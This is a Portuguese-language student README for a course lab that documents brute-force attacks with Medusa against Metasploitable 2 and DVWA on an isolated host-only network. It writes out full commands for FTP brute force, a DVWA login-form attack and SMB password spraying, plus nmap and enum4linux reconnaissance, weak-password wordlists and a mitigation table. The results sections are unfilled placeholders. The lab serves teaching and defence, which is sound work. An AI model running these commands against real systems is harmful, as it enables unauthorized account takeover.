# Laboratório de Ataques de Força Bruta com Medusa

> Projeto prático desenvolvido como parte do desafio de código da **Digital Innovation One (DIO)**, com o objetivo de simular ataques de força bruta em ambiente controlado e documentar as medidas de prevenção correspondentes.

⚠️ **Aviso:** Todos os testes aqui documentados foram realizados exclusivamente em um ambiente de laboratório isolado (rede host-only no VirtualBox), utilizando máquinas virtuais vulneráveis criadas para fins educacionais (Metasploitable 2 e DVWA). Nenhum sistema de produção ou de terceiros foi acessado. Este material tem finalidade puramente educacional, voltada ao aprendizado de segurança ofensiva e defensiva.

---

## 🎯 Objetivo

Compreender na prática como funcionam ataques de força bruta contra diferentes serviços (FTP, formulário web e SMB), utilizando o **Kali Linux** como máquina atacante e o **Medusa** como ferramenta principal, além de propor medidas de mitigação para cada cenário.

---

## 🧪 Ambiente de testes

| Item | Detalhe |
|---|---|
| Hypervisor | VirtualBox |
| Rede | Host-only (isolada da rede real) |
| Máquina atacante | Kali Linux — IP `192.168.56.XXX` |
| Máquina alvo | Metasploitable 2 — IP `192.168.56.YYY` |
| Aplicação web vulnerável | DVWA (rodando na própria Metasploitable 2) |
| Ferramenta principal | Medusa |
| Ferramenta de reconhecimento | Nmap |

> Substitua os IPs acima (`XXX` / `YYY`) pelos endereços reais atribuídos pelo VirtualBox na sua rede host-only. Você pode confirmá-los com `ip a` (Kali) e `ifconfig` (Metasploitable).

---

## 🔍 Reconhecimento inicial

Antes de qualquer ataque, foi feito um escaneamento de portas e serviços na máquina alvo:

```bash
nmap -sV 192.168.56.YYY
```

Isso permitiu identificar os serviços abertos relevantes para os testes: **FTP (21)**, **HTTP (80 — DVWA)** e **SMB (139/445)**.

---

## 📁 Wordlists utilizadas

Wordlists simples, criadas para fins didáticos, com usuários e senhas comuns/fracas associadas ao Metasploitable 2:

**`wordlists/users.txt`**
```
msfadmin
admin
user
root
```

**`wordlists/passwords.txt`**
```
msfadmin
password
123456
admin
toor
```

> Ajuste essas listas com os usuários/senhas reais que você utilizou nos seus testes.

---

## 💥 Ataques realizados

### 1. Força bruta em FTP

**Comando:**
```bash
medusa -h 192.168.56.YYY -u msfadmin -P wordlists/passwords.txt -M ftp
```

**Explicação dos parâmetros:**
- `-h`: endereço do host alvo
- `-u`: usuário fixo testado
- `-P`: caminho da wordlist de senhas
- `-M`: módulo do Medusa correspondente ao serviço (neste caso, `ftp`)

**Resultado:** [descreva aqui se a credencial foi encontrada, quantas tentativas foram necessárias, e inclua um print em `images/ftp-attack.png`]

---

### 2. Automação de tentativas em formulário web (DVWA)

**Comando:**
```bash
medusa -h 192.168.56.YYY -u admin -P wordlists/passwords.txt -M http -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

**Explicação dos parâmetros:**
- `-M http`: módulo HTTP do Medusa
- `-m FORM:...`: define o caminho do formulário de login, os campos de usuário/senha e a string que indica falha de autenticação (`F=`)

> Antes de rodar o ataque, é necessário ajustar o nível de segurança do DVWA para "low" (em *DVWA Security*) e obter o cookie de sessão/PHPSESSID válido para incluir no comando, conforme exigido pelo formulário.

**Resultado:** [descreva o resultado obtido e inclua um print em `images/dvwa-attack.png`]

---

### 3. Password spraying em SMB com enumeração de usuários

**Enumeração de usuários (exemplo com enum4linux ou similar):**
```bash
enum4linux -U 192.168.56.YYY
```

**Ataque de password spraying:**
```bash
medusa -h 192.168.56.YYY -U wordlists/users.txt -p "123456" -M smbnt
```

**Explicação dos parâmetros:**
- `-U`: wordlist de usuários (em vez de um único usuário fixo)
- `-p`: uma única senha testada contra todos os usuários (característica do *password spraying*, que evita bloqueio de conta por excesso de tentativas em um único usuário)
- `-M smbnt`: módulo SMB do Medusa

**Resultado:** [descreva o resultado obtido e inclua um print em `images/smb-attack.png`]

---

## 🛡️ Medidas de mitigação propostas

| Serviço | Vulnerabilidade explorada | Mitigação recomendada |
|---|---|---|
| FTP | Login anônimo/senhas fracas, sem bloqueio de tentativas | Desabilitar login anônimo; usar FTPS/SFTP; implementar `fail2ban` para bloqueio por IP após N tentativas |
| Web (DVWA) | Formulário de login sem limite de tentativas | Implementar CAPTCHA, rate limiting, bloqueio temporário de conta, autenticação multifator (MFA) |
| SMB | Enumeração de usuários exposta, senhas fracas | Desabilitar SMBv1, restringir enumeração anônima (RestrictAnonymous), políticas de senha forte, segmentação de rede, monitoramento de logs de autenticação |

---

## 📚 Aprendizados

[Escreva aqui 2–4 parágrafos sobre o que você aprendeu: diferenças entre os três tipos de ataque, dificuldades na configuração do ambiente, importância do isolamento de rede, e como essas técnicas se conectam com medidas defensivas reais.]

---

## 🗂️ Estrutura do repositório

```
.
├── README.md
├── wordlists/
│   ├── users.txt
│   └── passwords.txt
└── images/
    ├── ftp-attack.png
    ├── dvwa-attack.png
    └── smb-attack.png
```

---

## 🔗 Referências

- [Medusa – Documentação oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Kali Linux – Site oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Nmap – Manual oficial](https://nmap.org/book/)

---

## 👤 Autor

**Douglas Sabino**
Estagiário de TI | Estudante de Análise e Desenvolvimento de Sistemas
[GitHub](https://github.com/dgsabino-dev)
